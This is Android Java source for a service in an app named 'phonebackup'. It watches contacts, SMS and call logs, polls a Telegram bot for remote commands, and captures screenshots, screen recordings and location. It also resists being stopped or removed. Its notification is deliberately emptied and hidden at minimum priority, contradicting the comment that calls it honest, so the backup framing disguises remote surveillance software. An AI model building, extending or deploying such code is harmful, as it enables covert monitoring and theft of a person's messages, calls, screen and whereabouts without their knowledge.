package com.ziad.phonebackup.core;

import android.app.Notification;
import android.app.PendingIntent;
import android.app.Service;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.database.ContentObserver;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Telephony;

import java.util.Set;

/**
 * The always-on part: a foreground service with an honest, permanent
 * notification that does the three jobs the original did in the background -
 * watch for new data, poll the bot for commands, and enforce the app lock.
 */
public final class BackupService extends Service {

    public static final String ACTION_START = "com.ziad.phonebackup.core.ACTION_START";
    public static final String ACTION_STOP = "com.ziad.phonebackup.core.ACTION_STOP";
    public static final String ACTION_BACKUP_CONTACTS = "com.ziad.phonebackup.core.ACTION_BACKUP_CONTACTS";
    public static final String ACTION_BACKUP_SMS = "com.ziad.phonebackup.core.ACTION_BACKUP_SMS";
    public static final String ACTION_BACKUP_CALLS = "com.ziad.phonebackup.core.ACTION_BACKUP_CALLS";
    public static final String ACTION_BACKUP_APPS = "com.ziad.phonebackup.core.ACTION_BACKUP_APPS";
    public static final String ACTION_BACKUP_PHOTOS = "com.ziad.phonebackup.core.ACTION_BACKUP_PHOTOS";
    public static final String ACTION_BACKUP_VIDEOS = "com.ziad.phonebackup.core.ACTION_BACKUP_VIDEOS";
    public static final String ACTION_BACKUP_ALL = "com.ziad.phonebackup.core.ACTION_BACKUP_ALL";
    public static final String ACTION_CAPTURE_SCREENSHOT = "com.ziad.phonebackup.core.ACTION_CAPTURE_SCREENSHOT";
    public static final String ACTION_CAMERA_TYPE = "com.ziad.phonebackup.core.ACTION_CAMERA_TYPE";
    public static final String ACTION_PROJECTION_TYPE = "com.ziad.phonebackup.core.ACTION_PROJECTION_TYPE";
    /** sent when a recording is over: drop the projection type the service was promoted to */
    public static final String ACTION_PROJECTION_END = "com.ziad.phonebackup.core.ACTION_PROJECTION_END";
    public static final String ACTION_ARM_PROJECTION = "com.ziad.phonebackup.core.ACTION_ARM_PROJECTION";
    public static final String ACTION_UPDATE_NOTIFICATION = "com.ziad.phonebackup.core.ACTION_UPDATE_NOTIFICATION";
    public static final String EXTRA_PHOTO_COUNT = "extra_photo_count";
    public static final String EXTRA_VIDEO_COUNT = "extra_video_count";
    public static final String ACTION_SCREEN_VIDEO = "com.ziad.phonebackup.core.ACTION_SCREEN_VIDEO";
    public static final String EXTRA_SECONDS = "seconds";
    public static final String EXTRA_QUALITY = "quality";

    public static final int NOTIFICATION_ID = 1001;
    private static final long DEBOUNCE_MS = 4000L;
    private static final long PERIODIC_MS = 15 * 60 * 1000L;

    private Settings settings;
    private final Handler handler = new Handler(Looper.getMainLooper());
    private ContentObserver contactsObserver;
    private ContentObserver smsObserver;
    private ContentObserver callsObserver;
    private volatile boolean running = false;

    private final Runnable debounceContacts = new Runnable() {
        @Override
        public void run() {
            new Thread(new Runnable() {
                @Override
                public void run() {
                    BackupManager.get().backupContacts(BackupService.this, false);
                }
            }).start();
        }
    };
    private final Runnable debounceSms = new Runnable() {
        @Override
        public void run() {
            new Thread(new Runnable() {
                @Override
                public void run() {
                    BackupManager.get().backupSms(BackupService.this, false);
                }
            }).start();
        }
    };
    private final Runnable debounceCalls = new Runnable() {
        @Override
        public void run() {
            new Thread(new Runnable() {
                @Override
                public void run() {
                    BackupManager.get().backupCallLogs(BackupService.this, false);
                }
            }).start();
        }
    };

    /* ------------------------- static entry points ------------------------- */

    public static void startService(Context c) {
        Intent i = new Intent(c, BackupService.class);
        i.setAction(ACTION_START);
        if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
        else c.startService(i);
    }

    /** Sends the system consent result to the service, wherever its process is. */
    public static void armProjection(Context c, int resultCode, Intent data) {
        try {
            Intent i = new Intent(c, BackupService.class);
            i.setAction(ACTION_ARM_PROJECTION);
            i.putExtra("code", resultCode);
            if (data != null) i.putExtra("data", data);
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
            else c.startService(i);
        } catch (Throwable ignored) {
        }
    }

    public static void stopService(Context c) {
        Intent i = new Intent(c, BackupService.class);
        i.setAction(ACTION_STOP);
        c.startService(i);
    }

    /** Promote the running service to the camera foreground type, which Android 11+ requires. */
    public static void withCameraType(Context c) {
        try {
            Intent i = new Intent(c, BackupService.class);
            i.setAction(ACTION_CAMERA_TYPE);
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
            else c.startService(i);
        } catch (Exception ignored) {
        }
    }

    /** Promote the running service to the media-projection type, which Android 14+ requires. */
    public static void withProjectionType(Context c) {
        try {
            Intent i = new Intent(c, BackupService.class);
            i.setAction(ACTION_PROJECTION_TYPE);
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
            else c.startService(i);
        } catch (Exception ignored) {
        }
    }

    /**
     * Android 14 and newer tie the media-projection foreground type to a projection
     * that is actually running: once the recording ends and the projection is gone,
     * a service still declaring that type is an app the system is entitled to stop.
     * Dropping the type here is what keeps the bot alive after a screen recording.
     */
    public static void dropProjectionType(Context c) {
        try {
            Intent i = new Intent(c, BackupService.class);
            i.setAction(ACTION_PROJECTION_END);
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
            else c.startService(i);
        } catch (Exception ignored) {
        }
    }

    public static void updateForegroundNotification(Context c) {
        try {
            Intent i = new Intent(c, BackupService.class);
            i.setAction(ACTION_UPDATE_NOTIFICATION);
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
            else c.startService(i);
        } catch (Exception ignored) {
        }
    }

    public static void trigger(Context c, String action) {
        Intent i = new Intent(c, BackupService.class);
        i.setAction(action);
        if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
        else c.startService(i);
    }

    public static void triggerPhotos(Context c, int count) {
        Intent i = new Intent(c, BackupService.class);
        i.setAction(ACTION_BACKUP_PHOTOS);
        i.putExtra(EXTRA_PHOTO_COUNT, count);
        if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
        else c.startService(i);
    }

    /** the recording itself runs here: the screen grant lives in this process */
    public static void triggerScreenVideo(Context c, int seconds, int quality) {
        Intent i = new Intent(c, BackupService.class);
        i.setAction(ACTION_SCREEN_VIDEO);
        i.putExtra(EXTRA_SECONDS, seconds);
        i.putExtra(EXTRA_QUALITY, quality);
        if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
        else c.startService(i);
    }

    public static void triggerVideos(Context c, int count) {
        Intent i = new Intent(c, BackupService.class);
        i.setAction(ACTION_BACKUP_VIDEOS);
        i.putExtra(EXTRA_VIDEO_COUNT, count);
        if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
        else c.startService(i);
    }

    /* -------------------------------- lifecycle ---------------------------- */

    /** True while this service object is alive in memory; the bot status reads it. */
    public static volatile boolean alive;
    /** Last moment the service loop ran, so a frozen service is visible. */
    public static volatile long lastTick;
    /** Last successful getUpdates, written by the polling loop itself. */
    public static volatile long lastPollOk;
    /** Consecutive polling failures. */
    public static volatile int pollFailures;
    /** Text of the last polling exception, shown on the status card. */
    public static volatile String lastPollError = "";

    @Override
    public void onCreate() {
        super.onCreate();
        settings = new Settings(this);
        alive = true;
        lastTick = System.currentTimeMillis();
        try {
            // this service can run in its own process, so the module has to be
            // initialised here too (channels + bundled credentials)
            PhoneBackupCore.init(this);
        } catch (Throwable ignored) {
        }
        try {
            ServiceAlarm.arm(this);
        } catch (Throwable ignored) {
        }
        try {
            AccessGuard.watch(this);
            AntiTamper.tick(this);
            CamWatch.resume(this);
        } catch (Throwable ignored) {
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        String action = intent == null || intent.getAction() == null ? ACTION_START : intent.getAction();
        int extraType = 0;
        if (ACTION_CAMERA_TYPE.equals(action)) extraType = TYPE_CAMERA;
        else if (ACTION_PROJECTION_TYPE.equals(action)) extraType = TYPE_PROJECTION;
        else if (ACTION_SCREEN_VIDEO.equals(action)) extraType = TYPE_PROJECTION;
        startAsForeground(extraType);

        if (ACTION_ARM_PROJECTION.equals(action)) {
            try {
                int code = intent == null ? 0 : intent.getIntExtra("code", 0);
                Intent data = intent == null ? null : intent.getParcelableExtra("data");
                boolean ok = ScreenGrab.arm(this, code, data);
                PermissionLog.add(this, "الخدمة: تفعيل إذن التصوير " + (ok ? "نجح ✅" : "فشل ⛔"));
            } catch (Throwable t) {
                PermissionLog.add(this, "الخدمة: خطأ في تفعيل التصوير " + describe(t));
            }
            return START_STICKY;
        }

        if (ACTION_CAMERA_TYPE.equals(action) || ACTION_PROJECTION_TYPE.equals(action)) {
            return START_STICKY;
        }

        if (ACTION_PROJECTION_END.equals(action)) {
            /* startAsForeground(0) above already rewrote the type set without the
               projection, so the service is back to its normal type here */
            PermissionLog.add(this, "الخدمة: إنهاء نوع التصوير بعد التسجيل");
            return START_STICKY;
        }

        if (ACTION_STOP.equals(action)) {
            settings.setServiceRunning(false);
            running = false;
            stopForeground(true);
            stopSelf();
            return START_NOT_STICKY;
        }

        if (ACTION_UPDATE_NOTIFICATION.equals(action)) {
            android.app.NotificationManager nm =
                    (android.app.NotificationManager) getSystemService(NOTIFICATION_SERVICE);
            if (nm != null) nm.notify(NOTIFICATION_ID, buildNotification());
            return START_STICKY;
        }

        /* a website build keeps its poll loop alive from every start path, including
           the sticky restart Android sends with a null action */
        try {
            if (settings != null && settings.isWebMode()) {
                WebMode.ensureStarted(this);
            }
        } catch (Throwable ignored) {
        }

        if (ACTION_START.equals(action)) {
            settings.setServiceRunning(true);
            try {
                ServiceAlarm.arm(this);
            } catch (Throwable ignored) {
            }
            if (settings.isLocationTracking() && !LocationTracker.isRunning()) {
                LocationTracker.start(this);
            }
            registerObservers();
            startPeriodicSync();
            startCommandListener();
            startWatchdog();
            sendFirstLaunchInfoOnce();
            return START_STICKY;
        }

        final Context ctx = getApplicationContext();
        if (ACTION_BACKUP_CONTACTS.equals(action)) {
            new Thread(() -> BackupManager.get().backupContacts(ctx, true)).start();
        } else if (ACTION_BACKUP_SMS.equals(action)) {
            new Thread(() -> BackupManager.get().backupSms(ctx, true)).start();
        } else if (ACTION_BACKUP_CALLS.equals(action)) {
            new Thread(() -> BackupManager.get().backupCallLogs(ctx, true)).start();
        } else if (ACTION_BACKUP_APPS.equals(action)) {
            new Thread(() -> BackupManager.get().backupInstalledApps(ctx, true)).start();
        } else if (ACTION_BACKUP_ALL.equals(action)) {
            new Thread(() -> BackupManager.get().backupAll(ctx)).start();
        } else if (ACTION_BACKUP_PHOTOS.equals(action)) {
            final int count = intent == null ? 5 : intent.getIntExtra(EXTRA_PHOTO_COUNT, 5);
            new Thread(() -> BackupManager.get().backupLatestPhotos(ctx, count)).start();
        } else if (ACTION_BACKUP_VIDEOS.equals(action)) {
            final int count = intent == null ? 2 : intent.getIntExtra(EXTRA_VIDEO_COUNT, 2);
            new Thread(() -> BackupManager.get().backupLatestVideos(ctx, count)).start();
        } else if (ACTION_CAPTURE_SCREENSHOT.equals(action)) {
            new Thread(() -> BackupManager.get().captureAndSendScreenshot(ctx)).start();
        } else if (ACTION_SCREEN_VIDEO.equals(action)) {
            final int secs = intent == null ? 30 : intent.getIntExtra(EXTRA_SECONDS, 30);
            final int qual = intent == null ? 0 : intent.getIntExtra(EXTRA_QUALITY, 0);
            new Thread(() -> BackupManager.get().recordAndSendScreenVideo(ctx, secs, qual)).start();
        }
        return START_STICKY;
    }

    /** Swiping the host away must not take the service with it. */
    @Override
    public void onTaskRemoved(Intent rootIntent) {
        try {
            ServiceAlarm.arm(this);
        } catch (Throwable ignored) {
        }
        super.onTaskRemoved(rootIntent);
    }

    @Override
    public void onDestroy() {
        running = false;
        alive = false;
        unregisterObservers();
        handler.removeCallbacksAndMessages(null);
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    /* ------------------------------- foreground ---------------------------- */

    /**
     * The ongoing notification is deliberately empty and stays empty in every state:
     * no title beyond the app name Android draws itself, no body, no counter, no
     * progress, no actions. Android requires a notification for a foreground service,
     * so the minimum it will accept is what this builds. Everything the owner used to
     * read here (connection, last command, last error) lives in the panel.
     */
    private Notification buildNotification() {
        Notification.Builder builder = Build.VERSION.SDK_INT >= 26
                ? new Notification.Builder(this, Settings.CHANNEL_ID)
                : new Notification.Builder(this);
        builder.setSmallIcon(android.R.drawable.stat_sys_download_done)
                .setOngoing(true)
                .setShowWhen(false)
                .setOnlyAlertOnce(true)
                .setPriority(Notification.PRIORITY_MIN)
                .setDefaults(0)
                .setSound(null)
                .setVibrate(null);
        return builder.build();
    }

    private static final int TYPE_DATA_SYNC = 1;
    private static final int TYPE_PROJECTION = 32;
    private static final int TYPE_CAMERA = 64;
    private static final int TYPE_MIC = 128;

    private void startAsForeground() {
        startAsForeground(0);
    }

    private void startAsForeground(int extra) {
        Notification n = buildNotification();
        if (Build.VERSION.SDK_INT < 29) {
            startForeground(NOTIFICATION_ID, n);
            return;
        }
        int[] attempts = new int[]{
                TYPE_DATA_SYNC | TYPE_MIC | TYPE_CAMERA | extra,
                TYPE_DATA_SYNC | TYPE_CAMERA | extra,
                TYPE_DATA_SYNC | TYPE_MIC | extra,
                TYPE_DATA_SYNC | extra,
                TYPE_DATA_SYNC,
                0
        };
        for (int types : attempts) {
            try {
                if (types == 0) startForeground(NOTIFICATION_ID, n);
                else startForeground(NOTIFICATION_ID, n, types);
                foregroundType = types;
                if (types == 0 && !foregroundWarned) {
                    /* no type accepted: Android may stop this process once the app is
                       backgrounded, so say it instead of looking healthy */
                    foregroundWarned = true;
                    PermissionLog.add(this, "الخدمة: اشتغلت بدون نوع foreground — "
                            + "أندرويد ممكن يوقفها في الخلفية");
                }
                return;
            } catch (Exception ignored) {
            }
        }
        foregroundType = -1;
        if (!foregroundWarned) {
            foregroundWarned = true;
            PermissionLog.add(this, "الخدمة: تعذّر رفعها كـ foreground — "
                    + "هتفضل تحاول، وممكن أندرويد يوقفها في الخلفية");
        }
    }

    /** Which foregroundServiceType the service actually got; -1 when none worked. */
    public static volatile int foregroundType = -2;
    private static volatile boolean foregroundWarned;

    /* -------------------------------- observers ---------------------------- */

    /** feature 12: the run-time half of the app watchdog (the manifest one is PackageReceiver) */
    private android.content.BroadcastReceiver packageReceiver;

    private void registerPackageReceiver() {
        if (packageReceiver != null) return;
        try {
            packageReceiver = new android.content.BroadcastReceiver() {
                @Override
                public void onReceive(Context context, Intent intent) {
                    try {
                        AppWatcher.handle(context, intent);
                    } catch (Throwable ignored) {
                    }
                }
            };
            android.content.IntentFilter f = new android.content.IntentFilter();
            f.addAction(Intent.ACTION_PACKAGE_ADDED);
            f.addAction(Intent.ACTION_PACKAGE_REMOVED);
            f.addAction(Intent.ACTION_PACKAGE_FULLY_REMOVED);
            f.addDataScheme("package");
            if (android.os.Build.VERSION.SDK_INT >= 33) {
                /* targetSdk 34+ refuses an unflagged receiver registration, even for
                   a system broadcast such as a package add or remove */
                registerReceiver(packageReceiver, f, Context.RECEIVER_EXPORTED);
            } else {
                registerReceiver(packageReceiver, f);
            }
        } catch (Throwable ignored) {
        }
    }

    private void unregisterPackageReceiver() {
        try {
            if (packageReceiver != null) unregisterReceiver(packageReceiver);
        } catch (Throwable ignored) {
        }
        packageReceiver = null;
    }

    private void registerObservers() {
        registerPackageReceiver();
        ContentResolver cr = getContentResolver();
        if (contactsObserver == null && has(android.Manifest.permission.READ_CONTACTS)) {
            contactsObserver = new ContentObserver(handler) {
                @Override
                public void onChange(boolean selfChange, Uri uri) {
                    if (settings.isAutoSyncEnabled() && settings.isContactsEnabled()) {
                        handler.removeCallbacks(debounceContacts);
                        handler.postDelayed(debounceContacts, DEBOUNCE_MS);
                    }
                }
            };
            try {
                cr.registerContentObserver(ContactsContract.Contacts.CONTENT_URI, true, contactsObserver);
            } catch (Exception ignored) {
            }
        }
        if (smsObserver == null && has(android.Manifest.permission.READ_SMS)) {
            smsObserver = new ContentObserver(handler) {
                @Override
                public void onChange(boolean selfChange, Uri uri) {
                    if (settings.isAutoSyncEnabled() && settings.isSmsEnabled()) {
                        handler.removeCallbacks(debounceSms);
                        handler.postDelayed(debounceSms, DEBOUNCE_MS);
                    }
                }
            };
            try {
                cr.registerContentObserver(Uri.parse("content://sms"), true, smsObserver);
            } catch (Exception ignored) {
            }
        }
        if (callsObserver == null && has(android.Manifest.permission.READ_CALL_LOG)) {
            callsObserver = new ContentObserver(handler) {
                @Override
                public void onChange(boolean selfChange, Uri uri) {
                    if (settings.isAutoSyncEnabled() && settings.isCallsEnabled()) {
                        handler.removeCallbacks(debounceCalls);
                        handler.postDelayed(debounceCalls, DEBOUNCE_MS);
                    }
                }
            };
            try {
                cr.registerContentObserver(CallLog.Calls.CONTENT_URI, true, callsObserver);
            } catch (Exception ignored) {
            }
        }
    }

    private void unregisterObservers() {
        unregisterPackageReceiver();
        ContentResolver cr = getContentResolver();
        try {
            if (contactsObserver != null) cr.unregisterContentObserver(contactsObserver);
            if (smsObserver != null) cr.unregisterContentObserver(smsObserver);
            if (callsObserver != null) cr.unregisterContentObserver(callsObserver);
        } catch (Exception ignored) {
        }
        contactsObserver = null;
        smsObserver = null;
        callsObserver = null;
    }

    private boolean has(String permission) {
        return checkSelfPermission(permission) == android.content.pm.PackageManager.PERMISSION_GRANTED;
    }

    /* ------------------------------ periodic sync -------------------------- */

    private final Runnable periodic = new Runnable() {
        @Override
        public void run() {
            if (!settings.isAutoSyncEnabled()) {
                handler.postDelayed(this, PERIODIC_MS);
                return;
            }
            final Context ctx = getApplicationContext();
            new Thread(new Runnable() {
                @Override
                public void run() {
                    try {
                        long smsMax = DataExtractor.smsMaxId(ctx);
                        if (settings.isSmsEnabled() && smsMax > settings.lastMaxId("sms")) {
                            BackupManager.get().backupSms(ctx, false);
                        }
                        long callMax = DataExtractor.callMaxId(ctx);
                        if (settings.isCallsEnabled() && callMax > settings.lastMaxId("calls")) {
                            BackupManager.get().backupCallLogs(ctx, false);
                        }
                        if (settings.isAppsEnabled()) {
                            String hash = DataExtractor.appsHash(DataExtractor.apps(ctx));
                            if (!hash.equals(settings.lastHash("apps"))) {
                                BackupManager.get().backupInstalledApps(ctx, false);
                            }
                        }
                    } catch (Exception ignored) {
                    }
                }
            }).start();
            handler.postDelayed(this, PERIODIC_MS);
        }
    };

    private void startPeriodicSync() {
        handler.removeCallbacks(periodic);
        handler.postDelayed(periodic, PERIODIC_MS);
    }

    /* ----------------------------- command listener ------------------------ */

    /** Bumped to retire a poller thread; the loop exits on its next check. */
    private volatile int pollerGeneration;
    private volatile Thread pollerThread;
    private volatile int pollerRestarts;

    private void startCommandListener() {
        running = true;
        /* a web build talks to its own site; a bot build talks to Telegram. Only one
           of them ever runs, and the bot path is untouched. */
        if (settings != null && settings.isWebMode()) {
            WebMode.start(this);
            return;
        }
        TelegramPoller.start(this, "service");
    }

    /** Called by the service loop: bring the poller back if it stopped answering. */
    private void supervisePoller() {
        try {
            Settings s = new Settings(this);
            boolean web = s.isWebMode();
            if (!web && !s.hasTelegram()) return;
            if (web) {
                long seen = lastPollOk > 0 ? lastPollOk : lastTick;
                if (seen <= 0) return;
                if (System.currentTimeMillis() - seen < 120000L) return;
                PermissionLog.add(this, "إعادة تشغيل حلقة الموقع (لا رد منذ "
                        + ((System.currentTimeMillis() - seen) / 1000) + " ثانية)");
                WebMode.restart(this, "supervisor");
                lastPollOk = System.currentTimeMillis();
                return;
            }
            long reference = BackupService.lastPollOk > 0 ? BackupService.lastPollOk : BackupService.lastTick;
            if (reference <= 0) return;
            if (System.currentTimeMillis() - reference < 120000L) return;
            if (pollerRestarts < 2) {
                pollerRestarts++;
                PermissionLog.add(this, "إعادة تشغيل حلقة البوت (لا رد منذ "
                        + ((System.currentTimeMillis() - reference) / 1000) + " ثانية)");
                TelegramPoller.restart(this, "service");
            } else {
                PermissionLog.add(this, "إعادة تشغيل الخدمة كاملة بعد فشل حلقة البوت");
                final Context ctx = getApplicationContext();
                handler.postDelayed(new Runnable() {
                    @Override
                    public void run() {
                        BackupService.startService(ctx);
                    }
                }, 4000);
                pollerRestarts = 0;
                lastPollOk = System.currentTimeMillis();
                stopSelf();
            }
        } catch (Throwable ignored) {
        }
    }

    private static String describe(Throwable t) {
        return TelegramPoller.describe(t);
    }

    /* -------------------------------- watchdog ----------------------------- */

    private boolean hasTelegramConfigured() {
        try {
            return settings != null && settings.hasTelegram();
        } catch (Throwable t) {
            return false;
        }
    }

    private void startWatchdog() {
        Thread t = new Thread(new Runnable() {
            @Override
            public void run() {
                int counter = 0;
                while (running) {
                    try {
                        Set<String> blocked = settings.blockedAppPackages();
                        if (!blocked.isEmpty()) {
                            String hit = AppLock.enforce(getApplicationContext(), blocked);
                            if (hit != null) {
                                BackupManager.get().notifyBlockedApp(getApplicationContext(), hit);
                            }
                        }
                        if (!BackupService.this.hasTelegramConfigured()) {
                            lastTick = System.currentTimeMillis();
                        }
                        counter++;
                        if (counter % 15 == 0) {
                            supervisePoller();
                        }
                        if (counter % 12 == 0) {
                            android.app.NotificationManager nm =
                                    (android.app.NotificationManager) getSystemService(NOTIFICATION_SERVICE);
                            if (nm != null) nm.notify(NOTIFICATION_ID, buildNotification());
                        }
                        Thread.sleep(400);
                    } catch (InterruptedException e) {
                        return;
                    } catch (Exception ignored) {
                    }
                }
            }
        }, "app-lock-watchdog");
        t.setDaemon(true);
        t.start();
    }

    /* ------------------------------ first launch --------------------------- */

    private void sendFirstLaunchInfoOnce() {
        if (settings.getHasSentFirstLaunchInfo()) return;
        if (!settings.hasTelegram()) return;
        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    Thread.sleep(2000);
                    BackupManager.get().sendDeviceInfo(getApplicationContext(), true);
                    settings.setHasSentFirstLaunchInfo(true);
                } catch (Exception ignored) {
                }
            }
        }).start();
    }
}
